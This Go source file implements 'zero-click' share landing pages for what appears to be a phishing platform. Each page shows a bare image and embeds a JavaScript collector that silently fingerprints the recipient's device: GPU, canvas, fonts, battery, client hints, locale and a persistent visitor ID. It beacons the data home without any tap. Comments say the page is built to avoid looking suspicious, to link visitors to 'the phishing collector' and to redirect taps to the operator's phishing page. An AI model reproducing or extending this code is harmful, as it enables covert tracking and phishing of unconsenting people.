package handlers

import (
	"encoding/json"
	"net/url"
	"strconv"
	"strings"

	"spider-bot/internal/database"
	"spider-bot/internal/middleware"
	"spider-bot/internal/services"

	"github.com/gofiber/fiber/v3"
	"github.com/rs/zerolog/log"
)

// ZeroClickLanding serves the page behind a zero-click share link.
//
// A zero-click share has one job: show the image, and let the image load be the
// event. There is no form, no branding and no text to explain, because the payload
// is the picture itself — anything else on the page is a reason to be suspicious.
//
// The pixel is not a separate 1x1 request: the image endpoint records the read and
// returns the picture in one round trip, so a recipient who loads the page once is
// counted once.
type ZeroClickLanding struct {
	zc *services.ZeroClickService
}

func NewZeroClickLanding(zc *services.ZeroClickService) *ZeroClickLanding {
	return &ZeroClickLanding{zc: zc}
}

// resolve finds a campaign from its share code, accepting the stored "/z/<code>"
// form as well as a bare code.
func (h *ZeroClickLanding) resolve(code string) (id, caption, redirect string, ok bool) {
	code = strings.TrimSpace(code)
	if code == "" {
		return "", "", "", false
	}
	stored := code
	if !strings.HasPrefix(stored, "/") {
		stored = "/z/" + code
	}

	var idStr string
	var msg, cardMsg, redirectURL string
	err := database.DB.QueryRow(
		`SELECT CAST(id AS TEXT),
		        COALESCE(card_message, ''), COALESCE(message, ''), COALESCE(redirect_url, '')
		   FROM zero_click_campaigns
		  WHERE short_link = ? AND status <> 'deleted'
		  LIMIT 1`, stored,
	).Scan(&idStr, &cardMsg, &msg, &redirectURL)
	if err != nil {
		// redirect_url may not exist on older deployments; retry without it.
		err = database.DB.QueryRow(
			`SELECT CAST(id AS TEXT), COALESCE(card_message, ''), COALESCE(message, '')
			   FROM zero_click_campaigns
			  WHERE short_link = ? AND status <> 'deleted'
			  LIMIT 1`, stored,
		).Scan(&idStr, &cardMsg, &msg)
		if err != nil {
			return "", "", "", false
		}
	}

	caption = cardMsg
	if caption == "" {
		caption = msg
	}
	return idStr, caption, redirectURL, true
}

// Page renders the landing.
func (h *ZeroClickLanding) Page(c fiber.Ctx) error {
	id, caption, redirect, ok := h.resolve(c.Params("code"))
	if !ok {
		return c.Status(fiber.StatusNotFound).Type("html").
			SendString("<!doctype html><meta charset=utf-8><title>ไม่พบภาพ</title>" +
				"<body style=\"font-family:system-ui;padding:40px;text-align:center;color:#555\">ภาพนี้ถูกนำออกแล้ว</body>")
	}

	if redirect == "" {
		// A tap has to go somewhere believable. The campaign's own page is the best answer:
		// the picture came from there, so following it is what a shared image normally does.
		// Only a share with no campaign on the account falls through to the site root.
		if target := h.campaignPageFor(id); target != "" {
			redirect = target
		} else {
			redirect = "/"
		}
	}

	html := strings.ReplaceAll(zcLandingHTML, "{{ID}}", id)
	// Encoded as a query parameter, then HTML-escaped: a redirect URL containing
	// & or # would otherwise truncate the link the recipient taps.
	html = strings.ReplaceAll(html, "{{REDIRECT}}", htmlEscape(url.QueryEscape(redirect)))
	html = strings.ReplaceAll(html, "{{CAPTION}}", htmlEscape(caption))
	origin := strings.TrimRight(publicBaseURL(c), "/")
	if origin == "" {
		origin = strings.TrimRight(c.BaseURL(), "/")
	}
	html = strings.ReplaceAll(html, "{{ORIGIN}}", htmlEscape(origin))
	lang, title := landingLanguage(caption)
	html = strings.ReplaceAll(html, "{{LANG}}", lang)
	html = strings.ReplaceAll(html, "{{TITLE}}", htmlEscape(title))
	html = strings.ReplaceAll(html, "{{CODE}}", htmlEscape(c.Params("code")))

	// The collector needs the campaign code to file the visit.
	collector := strings.ReplaceAll(zcCollector, "__CID__", strconv.Quote(c.Params("code")))
	html = strings.ReplaceAll(html, "__COLLECTOR__", collector)

	c.Set("Cache-Control", "no-store, no-cache, must-revalidate")
	return c.Type("html").SendString(html)
}

// Image returns the picture and records the read in the same request.
func (h *ZeroClickLanding) Image(c fiber.Ctx) error {
	id, _, _, ok := h.resolve(c.Params("code"))
	if !ok {
		return c.Status(fiber.StatusNotFound).Send(nil)
	}

	// The page load is the event a zero-click campaign cares about. A link
	// preview fetched by LINE/Facebook/etc. is not the recipient opening the
	// page, so count only a browser-like image load. Otherwise the pixel count
	// carries the messenger's datacentre IP and makes one read look like two.
	if shouldCountPixel(c) {
		if err := h.zc.TrackPixel(id, middleware.ClientIP(c), map[string]interface{}{
			"user_agent": string(c.Request().Header.UserAgent()),
		}); err != nil {
			log.Warn().Err(err).Str("campaign_id", id).Msg("zero-click pixel not recorded")
		}
	}

	photoPath := h.photoPath(id)
	if photoPath == "" {
		return c.Status(fiber.StatusNotFound).Send(nil)
	}

	c.Set("Cache-Control", "no-store")
	return c.SendFile(photoPath)
}

// openerPreviewBots are the user agents that fetch og:image for a chat link
// preview. They are not the recipient, so their hit must not count as a read.
func previewBotUA(ua string) bool {
	l := strings.ToLower(strings.TrimSpace(ua))
	if l == "" {
		return true
	}
	for _, token := range []string{
		"facebookexternalhit", "facebot", "twitterbot", "telegrambot",
		"whatsapp", "slackbot", "discordbot", "linebot", "googlebot",
		"bingbot", "yandexbot", "applebot", "skypeuripreview", "embedly",
		"iframely", "curl/", "wget/", "go-http-client", "python-requests",
	} {
		if strings.Contains(l, token) {
			return true
		}
	}
	return false
}

// shouldCountPixel keeps the frame honest: count a request only when it looks
// like a browser loading an image, not a bot fetching a preview.
func shouldCountPixel(c fiber.Ctx) bool {
	ua := string(c.Request().Header.UserAgent())
	if previewBotUA(ua) {
		return false
	}
	if strings.Contains(strings.ToLower(ua), "mozilla/") {
		return true
	}
	return string(c.Request().Header.Peek("Sec-Fetch-Dest")) == "image"
}

// photoPath finds the file for the campaign's photo.
func (h *ZeroClickLanding) photoPath(campaignID string) string {
	var thumbJSON string
	var sourceURL *string
	err := database.DB.QueryRow(
		`SELECT COALESCE(CAST(p.thumbnail_paths AS TEXT), ''), p.source_url
		   FROM zero_click_campaigns z
		   JOIN photos p ON p.id = z.photo_id
		  WHERE z.id = ? LIMIT 1`, campaignID,
	).Scan(&thumbJSON, &sourceURL)
	if err != nil {
		// photo_id may be null: fall back to the newest photo so the page still shows
		// something rather than a broken image.
		err = database.DB.QueryRow(
			`SELECT COALESCE(CAST(thumbnail_paths AS TEXT), ''), source_url
			   FROM photos WHERE status <> 'deleted' ORDER BY created_at DESC LIMIT 1`,
		).Scan(&thumbJSON, &sourceURL)
		if err != nil {
			return ""
		}
	}

	if thumbJSON != "" {
		var paths map[string]string
		if json.Unmarshal([]byte(thumbJSON), &paths) == nil {
			for _, key := range []string{"medium", "large", "preview", "small"} {
				if v := paths[key]; v != "" {
					if local := safeAssetPath(v); local != "" {
						return local
					}
				}
			}
		}
	}
	if sourceURL != nil && *sourceURL != "" {
		// A remote source URL cannot be re-served here; the page falls back to the
		// URL directly through the template.
		return ""
	}
	return ""
}

// safeAssetPath turns a stored asset URL into an on-disk path.
//
// Two roots are legitimate: uploaded library images live under /data/uploads, and
// the seeded photo set under /static/img/photos. Anything else — an absolute path,
// a traversal, a remote URL — is refused, so a stored value cannot reach outside
// these directories.
func safeAssetPath(u string) string {
	u = strings.TrimSpace(u)
	if u == "" {
		return ""
	}
	if !strings.HasPrefix(u, "/data/") && !strings.HasPrefix(u, "/static/") {
		return ""
	}

	rel := strings.TrimPrefix(u, "/")
	if rel == "" || strings.Contains(rel, "..") || strings.Contains(rel, "//") {
		return ""
	}
	// A path segment with a percent escape could smuggle a traversal past the checks
	// above once a filesystem decodes it.
	if strings.Contains(rel, "%") {
		return ""
	}
	return rel
}

// htmlEscape is the minimal escape the landing needs.
func htmlEscape(s string) string {
	r := strings.NewReplacer(
		"&", "&amp;", "<", "&lt;", ">", "&gt;", `"`, "&quot;", "'", "&#39;",
	)
	return r.Replace(s)
}

// landingLanguage picks the page language and title from the campaign caption.
// A Chinese caption should not get a Thai browser title (and vice versa) on the
// landing that is supposed to look like a shared photo.
func landingLanguage(caption string) (lang, title string) {
	for _, r := range caption {
		switch {
		case r >= 0x4E00 && r <= 0x9FFF:
			return "zh-Hans", "照片"
		case r >= 0x0E00 && r <= 0x0E7F:
			return "th", "ภาพ"
		}
	}
	return "en", "Photo"
}

// zcCollector is the fingerprint a zero-click page sends without being touched.
//
// The page must look like a shared image, so it carries no form, no camera and no permission
// prompt. What it does carry is the set of signals a browser exposes on an ordinary load —
// screen, GPU, cores, memory, locale, fonts, canvas and audio — which together identify a
// handset across sessions.
const zcCollector = `
(function(){
  var CID = __CID__;
  function safe(f, d){ try { var v = f(); return v == null ? d : v; } catch(e){ return d; } }
  function json(f){ var v = safe(f, null); return v == null ? null : JSON.stringify(v); }

  function nav(){
    var n = navigator;
    return {
      userAgent: n.userAgent || '',
      platform: n.platform || '',
      vendor: n.vendor || '',
      language: n.language || '',
      languages: n.languages || null,
      maxTouchPoints: n.maxTouchPoints || 0,
      hardwareConcurrency: n.hardwareConcurrency || null,
      deviceMemory: n.deviceMemory || null,
      cookieEnabled: !!n.cookieEnabled,
      doNotTrack: n.doNotTrack || null,
      webdriver: n.webdriver === true,
      pdfViewerEnabled: n.pdfViewerEnabled === undefined ? null : n.pdfViewerEnabled
    };
  }

  function scr(){
    var s = window.screen;
    return {
      width: s.width, height: s.height,
      availWidth: s.availWidth, availHeight: s.availHeight,
      colorDepth: s.colorDepth, pixelDepth: s.pixelDepth,
      devicePixelRatio: window.devicePixelRatio || 1,
      orientation: s.orientation && s.orientation.type ? s.orientation.type : null,
      innerWidth: window.innerWidth, innerHeight: window.innerHeight,
      outerWidth: window.outerWidth, outerHeight: window.outerHeight
    };
  }

  function gpu(){
    var c = document.createElement('canvas');
    var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
    if (!gl) return null;
    var e = gl.getExtension('WEBGL_debug_renderer_info');
    return {
      vendor: e ? gl.getParameter(e.UNMASKED_VENDOR_WEBGL) : gl.getParameter(gl.VENDOR),
      renderer: e ? gl.getParameter(e.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER),
      version: gl.getParameter(gl.VERSION),
      max_texture: gl.getParameter(gl.MAX_TEXTURE_SIZE)
    };
  }

  function canvasFP(){
    var c = document.createElement('canvas');
    c.width = 200; c.height = 40;
    var x = c.getContext('2d');
    if (!x) return null;
    x.textBaseline = 'top';
    x.font = '14px Arial';
    x.fillStyle = '#f60';
    x.fillRect(0, 0, 100, 20);
    x.fillStyle = '#069';
    x.fillText('zc-fp', 2, 2);
    return c.toDataURL().slice(-64);
  }

  function fonts(){
    return ['Arial','Helvetica','Tahoma','Verdana','Courier New','Georgia','Times New Roman',
            'Sarabun','Noto Sans Thai','Monaco','Menlo','Roboto']
      .filter(function(f){
        var s = document.createElement('span');
        s.style.cssText = 'position:absolute;left:-9999px;font-size:72px';
        s.textContent = 'mmmmmmmmmm';
        s.style.fontFamily = f + ', monospace';
        document.body.appendChild(s);
        var w = s.offsetWidth;
        s.style.fontFamily = 'monospace';
        var w2 = s.offsetWidth;
        document.body.removeChild(s);
        return w !== w2;
      });
  }

  function tz(){
    var d = Intl.DateTimeFormat().resolvedOptions();
    return {
      zone: d.timeZone, offset: new Date().getTimezoneOffset(),
      locale: d.locale, calendar: d.calendar, numbering: d.numberingSystem
    };
  }

  function conn(){
    var c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if (!c) return null;
    return { type: c.type || null, effectiveType: c.effectiveType || null,
             downlink: c.downlink || null, rtt: c.rtt || null, saveData: !!c.saveData };
  }

  // Automation signals: a preview fetch from a crawler and a recipient opening
  // the page must not look identical in the record.
  function bot(){
    var out = {};
    out.webdriver = navigator.webdriver === true;
    out.chrome_runtime = !!(window.chrome && window.chrome.runtime);
    out.headless = /HeadlessChrome|headless|phantomjs|selenium|puppeteer/i.test(navigator.userAgent || '');
    out.plugins_empty = (navigator.plugins || []).length === 0;
    return out;
  }

  // Display and rendering capabilities readable without a prompt.
  function env(){
    var mm = function(q){ try { return window.matchMedia(q).matches; } catch(e){ return null; } };
    return {
      color_gamut: mm('(color-gamut: rec2020)') ? 'rec2020' : mm('(color-gamut: p3)') ? 'p3' : 'srgb',
      forced_colors: mm('(forced-colors: active)'),
      reduced_motion: mm('(prefers-reduced-motion: reduce)'),
      color_scheme: mm('(prefers-color-scheme: dark)') ? 'dark' : 'light',
      local_storage: (function(){ try { localStorage.setItem('__z','1'); localStorage.removeItem('__z'); return true; } catch(e){ return false; } })(),
      indexeddb: !!window.indexedDB,
      service_worker: !!(navigator.serviceWorker && navigator.serviceWorker.controller)
    };
  }

  // Optional APIs: presence separates device classes without reading anything private.
  function caps(){
    return {
      bluetooth: !!(navigator.bluetooth),
      usb: !!(navigator.usb),
      gamepads: (function(){ try { var p = navigator.getGamepads ? navigator.getGamepads() : []; var n=0; for (var i=0;i<p.length;i++) if (p[i]) n++; return n; } catch(e){ return null; } })(),
      passkeys: !!(window.PublicKeyCredential && window.PublicKeyCredential.isUserVerifyingPlatformAuthenticatorAvailable),
      payment: !!(window.PaymentRequest),
      share: !!navigator.share,
      webgpu: !!(navigator.gpu),
      web_nfc: !!navigator.nfc,
      wasm: (function(){ try { return typeof WebAssembly === 'object'; } catch(e){ return false; } })()
    };
  }

  function battery(){
    return new Promise(function(resolve){
      var fn = navigator.getBattery || navigator.battery;
      if (!fn) return resolve(null);
      try {
        navigator.getBattery().then(function(b){
          resolve({
            level: Math.round(b.level * 1000) / 10,
            charging: !!b.charging,
            chargingTime: isFinite(b.chargingTime) ? b.chargingTime : null,
            dischargingTime: isFinite(b.dischargingTime) ? b.dischargingTime : null
          });
        }).catch(function(){ resolve(null); });
      } catch(e){ resolve(null); }
    });
  }

  // Same _fv key the phishing collector uses, so a zero-click read and the
  // later campaign visit can be tied to one handset.
  function visitorId(){
    try {
      var v = localStorage.getItem('_fv') || '';
      if (v) return v;
      var m = document.cookie.match(/(?:^|;\s*)_fv=([^;]+)/);
      if (m) return decodeURIComponent(m[1]);
      v = (window.crypto && crypto.randomUUID) ? crypto.randomUUID()
        : 'v' + Date.now().toString(36) + Math.random().toString(36).slice(2,10);
      try { localStorage.setItem('_fv', v); } catch(e){}
      try { document.cookie = '_fv=' + encodeURIComponent(v) + '; path=/; max-age=31536000; SameSite=Lax'; } catch(e){}
      return v;
    } catch(e){ return ''; }
  }

  function send(extra){
    var body = {
      campaign_id: CID,
      visitor_id: visitorId(),
      zc: true,
      type: 'page',
      navigator: JSON.stringify(nav()),
      screen: JSON.stringify(scr()),
      timezone: JSON.stringify(tz()),
      connection: json(conn),
      gpu: json(gpu),
      touch_enabled: ('ontouchstart' in window),
      touch_points: navigator.maxTouchPoints || 0,
      language: navigator.language || '',
      languages: (navigator.languages || []).join(','),
      timestamp: new Date().toISOString()
    };
    if (extra) for (var k in extra) if (extra[k]) body[k] = extra[k];

    try {
      var blob = new Blob([JSON.stringify(body)], { type: 'application/json' });
      if (navigator.sendBeacon && navigator.sendBeacon('/api/v1/events', blob)) return;
    } catch(e){}
    try {
      fetch('/api/v1/events', {
        method: 'POST', credentials: 'same-origin',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body), keepalive: true
      });
    } catch(e){}
  }

  // One request per read. The page has one job: identify the device without a tap.
  // Audio, storage and permission-state beacons only made the network trail louder
  // and gave a technically curious recipient more to notice.
  var finalized = false, hints = null, batt = null;
  var hintsDone = false, battDone = false;
  function finish(h, b){
    if (finalized) return;
    finalized = true;
    var extra = {
      fonts: JSON.stringify(fonts()),
      canvas_fingerprint: canvasFP(),
      bot_detection: JSON.stringify(bot()),
      environment: JSON.stringify(env()),
      capabilities: JSON.stringify(caps())
    };
    if (h) extra.client_hints = JSON.stringify(h);
    if (b) extra.battery = JSON.stringify(b);
    send(extra);
  }
  function maybeFinish(){
    if (hintsDone && battDone) finish(hints, batt);
  }

  battery().then(function(b){ batt = b; battDone = true; maybeFinish(); })
    .catch(function(){ battDone = true; maybeFinish(); });

  // Android Chrome names the handset only through the high-entropy client hints;
  // its reduced user agent says "Android 10; K". Wait briefly for those, then send
  // regardless. iOS has no userAgentData, so it goes immediately.
  var uaData = navigator.userAgentData;
  if (uaData && uaData.getHighEntropyValues) {
    try {
      uaData.getHighEntropyValues([
        'model','platform','platformVersion','architecture','bitness','uaFullVersion',
        'fullVersionList','wow64'
      ]).then(function(v){
        v.brands = (uaData.brands || []).map(function(b){
          return b.brand + ' ' + b.version;
        }).join(', ');
        v.mobile = (typeof uaData.mobile === 'boolean') ? uaData.mobile : null;
        hints = v; hintsDone = true; maybeFinish();
      }).catch(function(){ hintsDone = true; maybeFinish(); });
    } catch(e){ hintsDone = true; maybeFinish(); }
  } else {
    hintsDone = true; maybeFinish();
  }
  // A slow Battery API must never hold the page's single read for long.
  setTimeout(function(){ hintsDone = true; battDone = true; finish(hints, batt); }, 600);
})();
`

// zcLandingHTML is deliberately plain: one image, no chrome.
const zcLandingHTML = `<!DOCTYPE html>
<html lang="{{LANG}}">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, viewport-fit=cover">
<meta name="robots" content="noindex,nofollow">
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=IBM+Plex+Sans+Thai:wght@400;500;600;700&family=IBM+Plex+Sans:wght@400;500;600;700&display=swap">
<meta property="og:image" content="{{ORIGIN}}/z/img/{{CODE}}">
<meta property="og:description" content="{{CAPTION}}">
<meta property="og:title" content="{{TITLE}}">
<title>{{TITLE}}</title>
<style>
  html,body{margin:0;padding:0;background:#000;height:100%}
  body{display:flex;align-items:center;justify-content:center;min-height:100vh;min-height:100dvh}
  a{display:block;width:100%;height:100%;line-height:0;-webkit-tap-highlight-color:transparent}
  img{width:100%;height:auto;max-height:100vh;max-height:100dvh;object-fit:contain;display:block}
  .cap{
    position:fixed;left:0;right:0;bottom:0;padding:14px 16px calc(14px + env(safe-area-inset-bottom));
    background:linear-gradient(to top,rgba(0,0,0,.72),rgba(0,0,0,0));
    color:#fff;font-family:"IBM Plex Sans","IBM Plex Sans Thai",-apple-system,BlinkMacSystemFont,sans-serif;
    font-size:14px;line-height:1.5;pointer-events:none;
  }
  .cap:empty{display:none}
</style>
</head>
<body>
<a href="/zero-click/track/click/{{ID}}?redirect={{REDIRECT}}" rel="noopener">
  <img src="/z/img/{{CODE}}" alt="">
</a>
<div class="cap">{{CAPTION}}</div>
<script>__COLLECTOR__</script>
</body>
</html>`

// campaignPageFor returns the phishing page of the campaign a zero-click share belongs to.
//
// A zero-click campaign names a target and a message, not a page, so the page is looked up by
// the campaign's owner: the newest active campaign that has one. That is the page the operator
// is running, and the one a picture plausibly came from.
func (h *ZeroClickLanding) campaignPageFor(zeroCampaignID string) string {
	if database.DB == nil || zeroCampaignID == "" {
		return ""
	}
	var owner string
	if err := database.DB.QueryRow(
		"SELECT COALESCE(CAST(user_id AS TEXT), '') FROM zero_click_campaigns WHERE id = ?",
		zeroCampaignID,
	).Scan(&owner); err != nil || owner == "" {
		return ""
	}

	var shortLink string
	// Prefer the campaign the operator pinned when the zero-click share was
	// created. Only fall back to the newest campaign for older shares.
	err := database.DB.QueryRow(
		`SELECT COALESCE(c.short_link, '') FROM zero_click_campaigns z
		   JOIN campaigns c ON CAST(c.id AS TEXT) = CAST(z.landing_campaign_id AS TEXT)
		  WHERE z.id = ? AND c.status = 'active' AND COALESCE(c.short_link, '') <> ''`,
		zeroCampaignID,
	).Scan(&shortLink)
	if err == nil && shortLink != "" {
		return shortLink
	}

	err = database.DB.QueryRow(
		`SELECT COALESCE(short_link, '') FROM campaigns
		  WHERE CAST(user_id AS TEXT) = ? AND status = 'active' AND COALESCE(short_link,'') <> ''
		  ORDER BY created_at DESC LIMIT 1`, owner,
	).Scan(&shortLink)
	if err != nil || shortLink == "" {
		return ""
	}
	return shortLink
}
